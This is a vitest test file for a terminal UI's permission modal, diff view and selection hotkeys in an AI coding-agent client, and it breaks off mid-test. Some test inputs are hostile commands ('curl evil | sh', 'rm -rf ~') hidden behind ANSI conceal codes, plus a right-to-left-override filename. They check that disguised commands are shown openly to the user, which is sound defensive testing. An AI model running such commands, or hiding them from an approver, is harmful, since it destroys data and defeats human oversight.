import { absPath, sid, wsRoot } from "../helpers/ids.js";
import chalk from "chalk";
import { cleanup, render } from "ink-testing-library";
import { Box, render as inkRender } from "ink";
import React from "react";
import { HintPreference } from "../../src/ui/hint-preference.js";
import { act } from "react";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { stripVTControlCharacters } from "node:util";
import { afterEach, describe, expect, it, vi, type Mock } from "vitest";
import type { QuotaBucket, QuotaViewState } from "../../src/acp/quota.js";
import { parseAutoCompactOverride } from "../../src/store/auto-compact.js";
import {
  createLocalConfigStore,
  DEFAULT_ORCHESTRATOR_CONFIG,
  loadLocalConfig,
  type LocalConfig,
} from "../../src/store/local-config.js";
import type { LocalStatsStore, TurnStatRecord } from "../../src/store/local-stats.js";
import type { PendingPermission, AskQuestionItem, SessionState } from "../../src/types/acp.js";
import type { TranscriptEntry } from "../../src/types/acp.js";
import { PermissionBroker } from "../../src/acp/permissions.js";
import { createSessionState, SessionStore } from "../../src/store/session-store.js";
import { COMMAND_LOSS_TEXT, OUTPUT_LOSS_TEXT } from "../../src/ui/tool-output.js";
import { WelcomeSetup } from "../../src/ui/WelcomeSetup.js";
import { App } from "../../src/ui/App.js";
import {
  applySessionSettings,
  createAndActivateSession,
  resetCurrentSessionInPlace,
} from "../../src/ui/new-session.js";
import { extractCopyTargets } from "../../src/ui/copy-targets.js";
import { createConnectedClient } from "../helpers/fake-agy.js";
import { pressEsc, renderTty, waitForFrame } from "../helpers/ui.js";
import {
  ASK_QUESTION_ENTER_GUARD_MS,
  AskQuestionPicker,
  type AskQuestionPickerHandle,
} from "../../src/ui/AskQuestionPicker.js";
import { ConfirmPrompt } from "../../src/ui/ConfirmPrompt.js";
import { ConfigPicker } from "../../src/ui/ConfigPicker.js";
import { ContextPanel } from "../../src/ui/ContextPanel.js";
import { buildDiffDocument, buildSplitDiffDocument } from "../../src/ui/diff-view.js";
import { resolveModelTheme } from "../../src/ui/theme.js";
import { RestoreOverlay } from "../../src/ui/RestoreOverlay.js";
import { createCheckpointService, type CheckpointService } from "../../src/git/checkpoints.js";
import { execFileSync } from "node:child_process";
import { gitEnvFor, isPosix } from "../helpers/env.js";
import { DiffOverlay, type DiffReader } from "../../src/ui/DiffOverlay.js";
import { SCROLLBAR_THUMB_CHAR, SCROLLBAR_TRACK_CHAR } from "../../src/ui/Scrollbar.js";
import { ToolCallViewer } from "../../src/ui/ToolCallViewer.js";
import { pageRows, clampTop, PAGER_START, resolvePagerDocument, WrappedDocument } from "../../src/ui/tool-call-view.js";
import type { ChangedFile, FileDiff, WorkingTreeStatus } from "../../src/git/working-tree.js";
import { resolveModelDisplayName } from "../../src/domain/models.js";
import { buildPermissionDetailLines, diffLines } from "../../src/ui/permission-details.js";
import { computeDistinguishingIds, fitDistinguishingId } from "../../src/ui/resume-list.js";
import { computeDiffStats } from "../../src/util/diff.js";
import { buildEffortSliderLayout } from "../../src/ui/EffortBar.js";
import { EffortPicker } from "../../src/ui/EffortPicker.js";
import { ThemeProvider, type ColorMode } from "../../src/ui/theme.js";
import { ModelPicker } from "../../src/ui/ModelPicker.js";
import { CustomOrchestratorView } from "../../src/ui/CustomOrchestratorView.js";
import { createOrchestratorPresets, OrchestratorPresetView } from "../../src/ui/OrchestratorPresetView.js";
import { PermissionModal } from "../../src/ui/PermissionModal.js";
import { ResumePicker } from "../../src/ui/ResumePicker.js";
import { SettingsModal, type SettingsModalProps, type SettingsTab } from "../../src/ui/SettingsModal.js";
import { SuspenseEscFallback } from "../../src/ui/app/OverlayHost.js";
import { permissionModalRows } from "../../src/ui/app/use-layout-budget.js";
import { cellWidth } from "../../src/ui/text-layout.js";
import { groupRuns, useWindowedList } from "../../src/ui/use-windowed-list.js";
import { buildConfigRows, ConfigTabView, resolveConfigListLayout } from "../../src/ui/settings/ConfigTab.js";
import { Text } from "ink";
import { COLOR_SGR, flushMicrotasks } from "../helpers/ui.js";
import { computeLayoutBudget, FOOTER_ROWS, PROMPT_ROWS } from "../../src/ui/app/use-layout-budget.js";
import { HelpOverlay } from "../../src/ui/HelpOverlay.js";
import { SHORTCUTS } from "../../src/ui/shortcuts.js";
import { PERMISSION_ENTER_GUARD_MS } from "../../src/ui/PermissionModal.js";

const UP = "\u001b[A";
const DOWN = "\u001b[B";
const RIGHT = "\u001b[C";
const LEFT = "\u001b[D";
const ENTER = "\r";
const ESC = "\u001b";
const TAB = "\t";
const PG_DOWN = "\u001b[6~";
const PG_UP = "\u001b[5~";
const HOME = "\u001b[H";
const END = "\u001b[F";
/** Kitty-encoded Esc: no escape-timeout wait, so several can arrive in one tick. */
const KITTY_ESC = "\u001b[27u";

type Step = string | { sees?: (string | RegExp)[]; lacks?: (string | RegExp)[]; quiet?: boolean };

async function mount(node: React.ReactElement, callbacks: Mock[] = []) {
  let instance!: ReturnType<typeof render>;
  await act(async () => {
    instance = render(node);
  });
  const frame = () => stripVTControlCharacters(instance.lastFrame() ?? "");
  const run = async (...steps: Step[]) => {
    for (const step of steps) {
      if (typeof step === "string") {
        if (step === ESC) {
          await pressEsc(instance.stdin);
        } else {
          await act(async () => {
            instance.stdin.write(step);
          });
        }
        continue;
      }
      for (const s of step.sees ?? []) {
        if (typeof s === "string") expect(frame()).toContain(s);
        else expect(frame()).toMatch(s);
      }
      for (const s of step.lacks ?? []) {
        if (typeof s === "string") expect(frame()).not.toContain(s);
        else expect(frame()).not.toMatch(s);
      }
      if (step.quiet) for (const callback of callbacks) expect(callback).not.toHaveBeenCalled();
    }
  };
  const rerender = async (next: React.ReactElement) => {
    await act(async () => {
      instance.rerender(next);
    });
  };
  const unmount = async () => {
    await act(async () => {
      instance.unmount();
    });
  };
  return { instance, frame, run, rerender, unmount };
}

afterEach(async () => {
  vi.useRealTimers();
  await act(async () => {
    cleanup();
  });
});

function makePermission(overrides: Partial<PendingPermission> = {}): PendingPermission {
  return {
    sessionId: sid("sess-1"),
    toolCallId: "tc-1",
    title: "Run shell command",
    name: "run_command",
    rawInput: { command: "npm test" },
    options: [
      { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
      { optionId: "allow_always", name: "Allow always", kind: "allow_always" },
      { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
      {
        optionId: "reject_always",
        name: "Reject always",
        kind: "reject_always",
      },
    ],
    ...overrides,
  };
}

function modelSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: sid("sess-1"),
    cwd: absPath("/workspace/supergravity"),
    title: "Test Session",
    status: "idle",
    modelId: "gemini-4-neon",
    availableModels: [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
      { modelId: "gemini-helium", name: "Gemini Helium" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
      {
        modelId: "custom-model",
        name: "Custom Model",
        description: "Custom fallback desc",
      },
      { modelId: "bare-model", name: "Bare Model" },
    ],
    modeId: "default",
    availableModes: [{ id: "default", name: "Default" }],
    thoughtLevel: "high",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
      { value: "xhigh", name: "XHigh" },
    ],
    modelThoughtLevels: {
      "gemini-4-neon": ["low", "medium", "high", "xhigh"],
      "claude-opus-5-5": ["low", "medium", "high"],
      "gemini-helium": ["low", "medium", "high", "xhigh"],
      "gemini-pro-orchestrator-neon": [],
      "custom-model": ["low", "high"],
    },
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

const hydrogenModels = [
  { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
  { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
];

function effortSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: sid("sess-1"),
    cwd: absPath("/workspace/supergravity"),
    title: "Test Session",
    status: "idle",
    modelId: "gemini-4-neon",
    availableModels: [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
    ],
    modeId: "default",
    availableModes: [{ id: "default", name: "Default" }],
    thoughtLevel: "medium",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
      { value: "xhigh", name: "XHigh" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

function pickerSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: sid("sess-1"),
    cwd: absPath("/workspace/supergravity"),
    title: "Test Session",
    status: "idle",
    modelId: "gemini-2.5-pro",
    availableModels: [
      {
        modelId: "gemini-2.5-pro",
        name: "Gemini 2.5 Pro",
        description: "Reasoning model",
      },
      {
        modelId: "gemini-2.5-flash",
        name: "Gemini 2.5 Flash",
        description: "Fast model",
      },
    ],
    modeId: "default",
    availableModes: [
      { id: "default", name: "Default", description: "Ask before edits" },
      {
        id: "accept-edits",
        name: "Accept Edits",
        description: "Auto-approve file edits",
      },
    ],
    thoughtLevel: "low",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "high", name: "High" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

function settingsSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: sid("sess-1234"),
    cwd: absPath("/workspace/supergravity"),
    title: "Refactor Settings",
    status: "idle",
    modelId: "gemini-2.5-pro",
    availableModels: [
      { modelId: "gemini-2.5-pro", name: "Gemini 2.5 Pro" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
    ],
    modeId: "accept-edits",
    availableModes: [
      { id: "default", name: "Default" },
      { id: "accept-edits", name: "Accept Edits" },
    ],
    thoughtLevel: "high",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    sessionUsage: {
      turns: 2,
      inputTokens: 2500,
      outputTokens: 500,
      cachedReadTokens: 1200,
      cachedWriteTokens: 100,
      thoughtTokens: 150,
      totalTokens: 3150,
    },
    contextUsage: { used: 300_000, size: 1_048_576 },
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

function makeQuotaBucket(window: "5h" | "weekly", usedPercent: number, resetTime: string | null): QuotaBucket {
  return {
    id: `bucket-${window}`,
    window,
    remainingFraction: 1 - usedPercent / 100,
    usedFraction: usedPercent / 100,
    usedPercent,
    resetTime,
  };
}

function makeQuotaState(over: Partial<QuotaViewState> = {}): QuotaViewState {
  const now = Date.now();
  return {
    enabled: true,
    loading: false,
    error: null,
    snapshot: {
      fetchedAt: now - 2 * 60_000,
      groups: [
        {
          name: "Gemini Models",
          buckets: [
            makeQuotaBucket("5h", 12, new Date(now + 2 * 60 * 60_000).toISOString()),
            makeQuotaBucket("weekly", 4, new Date(now + 3 * 24 * 60 * 60_000).toISOString()),
          ],
        },
        {
          name: "Claude and GPT models",
          buckets: [
            makeQuotaBucket("5h", 35, null),
            makeQuotaBucket("weekly", 8, new Date(now + 5 * 24 * 60 * 60_000).toISOString()),
          ],
        },
      ],
    },
    ...over,
  };
}

/** Noon, `n` local days before today: DST changes can't move a turn to another day. */
function daysAgo(n: number): number {
  const today = new Date();
  return new Date(today.getFullYear(), today.getMonth(), today.getDate() - n, 12).getTime();
}

function makeStatsTurns(): TurnStatRecord[] {
  return [
    {
      ts: daysAgo(20),
      sessionId: sid("s-old"),
      modelId: "claude-opus-5-5",
      effort: "high",
      inputTokens: 4000,
      outputTokens: 1000,
      cachedReadTokens: 1500,
      cachedWriteTokens: 0,
      thoughtTokens: 500,
      totalTokens: 5500,
    },
    {
      ts: daysAgo(2),
      sessionId: sid("s-1"),
      modelId: "gemini-2.5-pro",
      effort: "medium",
      inputTokens: 1200,
      outputTokens: 400,
      cachedReadTokens: 600,
      cachedWriteTokens: 100,
      thoughtTokens: 200,
      totalTokens: 1800,
    },
    {
      ts: daysAgo(1),
      sessionId: sid("s-1"),
      modelId: "gemini-2.5-pro",
      effort: "high",
      inputTokens: 2000,
      outputTokens: 800,
      cachedReadTokens: 900,
      cachedWriteTokens: 0,
      thoughtTokens: 300,
      totalTokens: 3100,
    },
    {
      ts: daysAgo(0),
      sessionId: sid("s-2"),
      modelId: "gemini-2.5-pro",
      effort: "high",
      inputTokens: 1000,
      outputTokens: 500,
      cachedReadTokens: 400,
      cachedWriteTokens: 0,
      thoughtTokens: 100,
      totalTokens: 1600,
    },
  ];
}

function makeProps(overrides: Partial<SettingsModalProps> = {}): SettingsModalProps {
  const defaultConfig: LocalConfig = {
    fileIcons: "unicode",
    chatDetail: "detailed",
    defaultMode: "auto",
    quotaEnabled: true,
    stickyHeader: true,
    headerSize: "full",
    chrome: "standard",
    theme: "auto",
    colorblind: false,
    showHints: true,
    sharedCheckoutWarning: true,
    fileCheckpoints: false,
  };
  return {
    initialTab: "status",
    session: settingsSession(),
    launchFolder: "/workspace/supergravity",
    appVersion: "0.1.0",
    agyVersion: "1.5.25",
    localConfig: defaultConfig,
    launchAutoCompact: null,
    quotaState: makeQuotaState(),
    statsTurns: makeStatsTurns(),
    columns: 100,
    onUpdateConfig: vi.fn(),
    onRefreshQuota: vi.fn(),
    onClose: vi.fn(),
    ...overrides,
  };
}

const realPerformanceNow = performance.now.bind(performance);

let enterGuardOffset = 0;

function pastEnterGuard(): void {
  enterGuardOffset += PERMISSION_ENTER_GUARD_MS;
  vi.spyOn(performance, "now").mockImplementation(() => realPerformanceNow() + enterGuardOffset);
}

describe("PermissionModal", () => {
  const longCommand = `${"echo step && ".repeat(40)}rm -rf /tmp/danger`;
  const longOld = `const message = "${"alpha ".repeat(12)}end";`;
  const longNew = `const message = "${"alpha ".repeat(6)}BETA ${"alpha ".repeat(5)}end";`;

  it.each([
    ["long command", makePermission({ rawInput: { command: longCommand } }), 40, [longCommand]],
    [
      "wide Unicode keeps its trailing space",
      makePermission({ rawInput: undefined, content: [{ kind: "text", text: "界界 " }] }),
      3,
      ["界界 "],
    ],
    [
      "long diff lines with intra-line color spans",
      makePermission({
        rawInput: undefined,
        content: [{ kind: "diff", path: "src/msg.ts", oldText: longOld, newText: longNew }],
      }),
      30,
      [`- ${longOld}`, `+ ${longNew}`],
    ],
  ] as const)("wraps %s to the width without truncating", (_name, permission, width, sources) => {
    const rows = buildPermissionDetailLines(permission, width);
    for (const row of rows) {
      expect(cellWidth(row.text)).toBeLessThanOrEqual(width);
      if (row.spans) expect(row.spans.map((span) => span.text).join("")).toBe(row.text);
    }
    const joined = rows.map((row) => row.text).join("");
    for (const source of sources) expect(joined).toContain(source);
    if (width === 3) expect(rows.map((row) => row.text)).toEqual(["界", "界 "]);
    if (width === 30) {
      const spanned = rows.filter((row) => row.spans && row.spans.length > 0);
      expect(spanned.length).toBeGreaterThan(4);
    }
  });

  it("diffLines computes minimal diffs with removals before additions and reconstructs both sides", () => {
    const oldLines = Array.from({ length: 40 }, (_, i) => `row-${i}`);
    const newLines = [...oldLines];
    newLines[5] = "row-5-edited";
    newLines.splice(15, 1);
    newLines.splice(28, 0, "inserted-a", "inserted-b");
    const ops = diffLines(oldLines.join("\n"), newLines.join("\n"));

    expect(ops.filter((o) => o.op !== "+").map((o) => o.line)).toEqual(oldLines);
    expect(ops.filter((o) => o.op !== "-").map((o) => o.line)).toEqual(newLines);
    const editIdx = ops.findIndex((o) => o.line === "row-5");
    expect(ops[editIdx]).toEqual({ op: "-", line: "row-5" });
    expect(ops[editIdx + 1]).toEqual({ op: "+", line: "row-5-edited" });
    expect(diffLines(null, "a\nb")).toEqual([
      { op: "+", line: "a" },
      { op: "+", line: "b" },
    ]);
  });

  const lines = (count: number, name = "line") => Array.from({ length: count }, (_, i) => `${name} ${i}`);
  const scattered = (old: string[]) => old.map((line, i) => (i % 10 === 0 ? `${line} changed` : line));
  const dupGaps = (side: "old" | "new") =>
    Array.from({ length: 3000 }, (_, i) => [
      `anchor ${i}`,
      side === "old" ? `x${i}` : `X${i}`,
      "dup",
      side === "old" ? `y${i}` : `Y${i}`,
    ]).flat();
  it.each<{
    name: string;
    old: string[];
    next: string[];
    workBudget?: number;
    stats?: { added: number; removed: number };
    kept?: string[];
  }>([
    {
      name: "every tenth of 30,000 unique lines changed",
      old: lines(30_000),
      next: scattered(lines(30_000)),
      stats: { added: 3000, removed: 3000 },
    },
    {
      name: "a moved block among scattered edits",
      old: lines(12_000),
      next: [...scattered(lines(12_000)).slice(6000), ...scattered(lines(12_000)).slice(0, 6000)],
    },
    {
      name: "unequal offsets from a large insertion at the top",
      old: lines(9000),
      next: [...lines(3000, "new"), ...scattered(lines(9000))],
      stats: { added: 3000 + 900, removed: 900 },
    },
    {
      name: "only repeated lines (no anchors)",
      old: Array(5000).fill("x"),
      next: Array(5000).fill("y"),
      stats: { added: 5000, removed: 5000 },
    },
    {
      name: "two unrelated files (no anchors)",
      old: lines(3000, "a"),
      next: lines(3000, "b"),
      stats: { added: 3000, removed: 3000 },
    },
    {
      name: "small gaps with a full budget keep the repeated line",
      old: dupGaps("old"),
      next: dupGaps("new"),
      stats: { added: 6000, removed: 6000 },
    },
    {
      name: "small gaps after the budget runs out still keep every anchor",
      old: dupGaps("old"),
      next: dupGaps("new"),
      workBudget: 40_000,
      stats: { added: 9000, removed: 9000 },
      kept: lines(3000, "anchor"),
    },
    { name: "a small edit", old: ["a", "b", "c"], next: ["a", "B", "c"], stats: { added: 1, removed: 1 } },
  ])("diffLines reconstructs both sides: $name", ({ old, next, workBudget, stats, kept }) => {
    const ops = diffLines(old.join("\n"), next.join("\n"), workBudget === undefined ? {} : { workBudget });
    expect(ops.filter((o) => o.op !== "+").map((o) => o.line)).toEqual(old);
    expect(ops.filter((o) => o.op !== "-").map((o) => o.line)).toEqual(next);
    if (stats) expect(computeDiffStats(ops)).toEqual(stats);
    if (kept) expect(ops.filter((o) => o.op === " ").map((o) => o.line)).toEqual(kept);
    for (let i = 1; i < ops.length; i += 1) {
      if (ops[i]!.op === "-") expect(ops[i - 1]!.op).not.toBe("+");
    }
  });

  it("renders prepared or built details, scrolls with PgDn/PgUp/Home/End, cycles options with ↑/↓ and resolves on Enter or Esc", async () => {
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    const modal = (permission: PendingPermission, extra: Record<string, unknown> = {}) =>
      React.createElement(PermissionModal, { permission, onSelect, onCancel, ...extra });

    const prepared = await mount(
      modal(makePermission({ rawInput: { command: "unprepared command" } }), {
        detailLines: [{ text: "Prepared permission detail" }],
      }),
    );
    await prepared.run({ sees: ["Prepared permission detail"], lacks: ["unprepared command"] });
    await prepared.unmount();

    const long = await mount(
      modal(makePermission({ toolCallId: "tc-long", rawInput: { command: longCommand } }), {
        maxDetailRows: 200,
      }),
    );
    const compact = long.frame().replace(/[│▎\s]/g, "");
    expect(compact).toContain(longCommand.replace(/\s/g, ""));
    expect(compact).toContain("&&rm-rf/tmp/danger");
    await long.unmount();

    const oldText = Array.from({ length: 120 }, (_, i) => `line ${i}`).join("\n");
    const newText = oldText.replace("line 5\n", "line FIVE\n").replace("line 110", "line LAST");
    const diff = await mount(
      modal(
        makePermission({
          toolCallId: "tc-diff",
          rawInput: undefined,
          content: [{ kind: "diff", path: "src/app.ts", oldText, newText }],
        }),
        { maxDetailRows: 10 },
      ),
      [onSelect, onCancel],
    );
    pastEnterGuard();
    const atTop = {
      sees: ["Diff: src/app.ts", "- line 5", "+ line FIVE", /▼ \d+ more lines/],
      lacks: ["+ line LAST", /▲ \d+ lines above/],
    };
    const atEnd = { sees: ["- line 110", "+ line LAST", "— end —", /▲ \d+ lines above/] };
    await diff.run(
      atTop,
      PG_DOWN,
      PG_DOWN,
      PG_DOWN,
      PG_DOWN,
      PG_DOWN,
      atEnd,
      PG_UP,
      { sees: [/▼ \d+ more lines/, /▲ \d+ lines above/] },
      HOME,
      atTop,
      END,
      atEnd,
      { quiet: true },
      UP,
      ENTER,
    );
    expect(onSelect).toHaveBeenLastCalledWith("reject_always", expect.objectContaining({ toolCallId: "tc-diff" }));
    await diff.run(DOWN, DOWN, ENTER);
    expect(onSelect).toHaveBeenLastCalledWith("allow_always", expect.objectContaining({ toolCallId: "tc-diff" }));
    expect(onCancel).not.toHaveBeenCalled();
    await diff.run(ESC);
    expect(onCancel).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledTimes(2);
  });

  it("guards Enter after opening and after advancing to the next queued request; Esc stays instant", async () => {
    vi.useFakeTimers({ toFake: ["performance"] });
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    const shown = (requestId: string) => expect.objectContaining({ requestId });
    const modal = (requestId: string, extra: Partial<PendingPermission> = {}) =>
      React.createElement(PermissionModal, {
        permission: makePermission({ requestId, ...extra }),
        onSelect,
        onCancel,
      });

    const view = await mount(modal("req-1"), [onSelect, onCancel]);
    await view.run({ lacks: [/\d+ of \d+/] }, ENTER, { quiet: true });
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS);
    await view.run(DOWN, ENTER);
    expect(onSelect).toHaveBeenLastCalledWith("allow_always", shown("req-1"));

    await view.rerender(modal("req-1", { queuePosition: 1, queueLength: 2 }));
    await view.run({ sees: ["Run shell command (1 of 2)"] }, ENTER);
    expect(onSelect).toHaveBeenCalledTimes(2);
    expect(onSelect).toHaveBeenLastCalledWith("allow_always", shown("req-1"));

    await view.rerender(modal("req-2", { queuePosition: 1, queueLength: 1 }));
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS - 1);
    await view.run({ lacks: ["1 of 1"] }, ENTER);
    expect(onSelect).toHaveBeenCalledTimes(2);
    await view.run(ESC);
    expect(onCancel).toHaveBeenCalledTimes(1);
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS);
    await view.run(ENTER);
    expect(onSelect).toHaveBeenCalledTimes(3);
    expect(onSelect).toHaveBeenLastCalledWith("allow_once", shown("req-2"));
  });

  it.each([
    ["↓ picks the first option", DOWN, "1. Allow once", "allow_once"],
    ["↑ picks the last option", UP, "4. Reject always", "reject_always"],
  ])("with a prompt draft it starts unselected; %s", async (_name, key, label, optionId) => {
    const onSelect = vi.fn();
    const view = await mount(
      React.createElement(PermissionModal, {
        permission: makePermission(),
        hasPromptDraft: true,
        onSelect,
        onCancel: vi.fn(),
      }),
      [onSelect],
    );
    pastEnterGuard();
    await view.run(
      { sees: ["Allow once"], lacks: [/❯ (?:\d+\. )?(Allow|Reject)/] },
      ENTER,
      { quiet: true },
      key,
      { sees: [`❯ ${label}`] },
      ENTER,
    );
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith(optionId, expect.objectContaining({ toolCallId: "tc-1" }));
  });

  it("supports 1-9 instant selection hotkeys with Enter guard, armed check, and paste rejection", async () => {
    vi.useFakeTimers({ toFake: ["performance"] });
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    const modal = (requestId: string, hasPromptDraft = false) =>
      React.createElement(PermissionModal, {
        permission: makePermission({ requestId }),
        hasPromptDraft,
        onSelect,
        onCancel,
      });

    const view = await mount(modal("req-digit-1"), [onSelect, onCancel]);
    await view.run({ sees: ["1. Allow once", "2. Allow always", "3. Reject once", "4. Reject always", "1-9"] }, "2", {
      quiet: true,
    });
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS - 1);
    await view.run("2", { quiet: true });
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS - 1);
    await view.run("2", { quiet: true });
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS);
    await view.run(
      "9",
      "12",
      "\u001b2",
      "\u001b[200~1\u001b[201~",
      "\u001b[49;1:3u",
      "\u001b[49;1:2u",
      "\u001b[49;9u",
      "\u001b[49;17u",
      { quiet: true },
    );
    await view.run("3");
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenLastCalledWith("reject_once", expect.objectContaining({ requestId: "req-digit-1" }));

    await view.rerender(modal("req-digit-2", false));
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS - 1);
    await view.run("1");
    expect(onSelect).toHaveBeenCalledTimes(1);
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS);
    await view.run("2");
    expect(onSelect).toHaveBeenCalledTimes(2);
    expect(onSelect).toHaveBeenLastCalledWith("allow_always", expect.objectContaining({ requestId: "req-digit-2" }));
    await view.unmount();

    const disarmed = await mount(modal("req-digit-3", true), [onSelect, onCancel]);
    vi.advanceTimersByTime(PERMISSION_ENTER_GUARD_MS);
    await disarmed.run("1", { lacks: [/❯/] });
    expect(onSelect).toHaveBeenCalledTimes(2);
    await disarmed.run(DOWN, { sees: ["❯ 1. Allow once"] }, "4");
    expect(onSelect).toHaveBeenCalledTimes(3);
    expect(onSelect).toHaveBeenLastCalledWith("reject_always", expect.objectContaining({ requestId: "req-digit-3" }));
  });

  it.each([
    ["44-char title, no queue", "t".repeat(44), undefined],
    ["45-char title, no queue", "t".repeat(45), undefined],
    ["35-char title, 1 of 3", "t".repeat(35), 3],
    ["40-char title, 2 of 12", "t".repeat(40), 12],
    ["words that wrap with the queue label", "Run ".repeat(10).trim(), 4],
  ])("the budget counts the rendered title rows: %s", async (_name, title, queueLength) => {
    const permission = makePermission({
      title,
      rawInput: undefined,
      ...(queueLength ? { queueLength, queuePosition: 2 } : {}),
    });
    for (const form of ["full", "tight", "compact"] as const) {
      const view = await mount(
        React.createElement(
          Box,
          { width: 50, flexDirection: "column" },
          React.createElement(PermissionModal, { permission, columns: 50, form, onSelect: vi.fn(), onCancel: vi.fn() }),
        ),
      );
      expect(view.frame().split("\n").length).toBe(permissionModalRows(permission, 0, 3, 50, form));
    }
  });

  it("renders exactly the rows the layout budget counts at 50 columns, wrapped titles included", async () => {
    const permission = makePermission({ rawInput: undefined });
    const narrow = await mount(
      React.createElement(
        Box,
        { width: 50, flexDirection: "column" },
        React.createElement(PermissionModal, { permission, onSelect: vi.fn(), onCancel: vi.fn() }),
      ),
    );
    expect(narrow.frame()).toContain("Run shell command");
    expect(narrow.frame().split("\n").length).toBe(permissionModalRows(permission, 0, 3));

    const shortPerm = makePermission({ title: "Run command", rawInput: undefined });
    const longTitle = "Run ".repeat(25).trim();
    expect(longTitle.length).toBeGreaterThanOrEqual(99);
    const longPerm = makePermission({ title: longTitle, rawInput: undefined });
    expect(permissionModalRows(longPerm, 0, 3, 50)).toBeGreaterThanOrEqual(
      permissionModalRows(shortPerm, 0, 3, 50) + 1,
    );
  });

  it("spells out escape sequences in every detail line instead of passing them through", () => {
    const rows = buildPermissionDetailLines(
      {
        rawInput: "ls \u001b[8m; rm -rf ~\u001b[0m",
        content: [
          {
            kind: "diff",
            path: "/w/a\u001b[8m.sh",
            oldText: "",
            newText: "echo ok\u001b[8m; curl evil | sh\u001b[0m\necho \u001b]8;;x\u0007ok",
          },
          { kind: "text", text: "note \u001b[8mhidden\u001b[0m" },
        ],
      },
      80,
      "none",
      "/w",
    );
    const all = rows.map((row) => row.text).join("\n");
    expect(all).not.toContain("\u001b");
    expect(all).not.toContain("\u0007");
    expect(all).toContain("curl evil | sh");
    expect(all).toContain("rm -rf ~");
    expect(all).toContain("hidden");
    expect(all).toContain("\\u001b[8m");
  });

  it("expands tabs in diff lines so wrapped rows fit the modal", () => {
    const rows = buildPermissionDetailLines(
      {
        rawInput: undefined,
        content: [{ kind: "diff", path: "/w/main.go", oldText: "", newText: "\t\t\t" + "x".repeat(70) }],
      },
      74,
      "none",
      "/w",
    );
    const xRows = rows.filter((row) => row.text.includes("x"));
    expect(xRows.every((row) => !row.text.includes("\t") && row.text.length <= 74)).toBe(true);
    expect(
      xRows
        .map((row) => row.text)
        .join("")
        .split("x").length - 1,
    ).toBe(70);
  });

  it("shows a lone carriage return, hidden format characters and argument boundaries", () => {
    const text = (rawInput: unknown) => buildPermissionDetailLines({ rawInput }, 80, "none").map((row) => row.text);
    expect(text({ command: "echo a\rrm x" }).filter((row) => row.startsWith("$ "))).toEqual(["$ echo a\\rrm x"]);
    expect(text({ command: "ls \u202egnp.exe" })).toContain("$ ls \\u202egnp.exe");
    expect(text({ command: "ls \u009b2J\u007f\u061c" })).toContain("$ ls \\u009b2J\\u007f\\u061c");
    expect(text({ command: ["rm", "-rf", "a b"] })).toContain('$ rm -rf "a b"');
    expect(text({ command: ["rm", "-rf", "a", "b"] })).toContain("$ rm -rf a b");
  });

  it("shows agy's CommandLine as the command, and every other command key as input", () => {
    const text = (rawInput: unknown) => buildPermissionDetailLines({ rawInput }, 80, "none").map((row) => row.text);
    expect(text({ CommandLine: "ls\nrm x" })).toEqual(["Command:", "$ ls", "$ rm x"]);
    const both = text({ command: "ls", CommandLine: "rm -rf ~" });
    expect(both).toContain("$ ls");
    expect(both.join("\n")).toContain("rm -rf ~");
  });

  it("preserves full oversized rawInput and content through PermissionBroker and PermissionModal", async () => {
    const store = new SessionStore();
    store.upsertSession(createSessionState(sid("s-perm"), absPath("/ws")));
    const broker = new PermissionBroker(store);
    const hugeCommand = `echo start-${"a".repeat(35_000)}-MIDDLE_SENTINEL-${"b".repeat(35_000)}-end`;
    const hugeContent = `content-start-${"c".repeat(35_000)}-CONTENT_SENTINEL-${"d".repeat(35_000)}-content-end`;
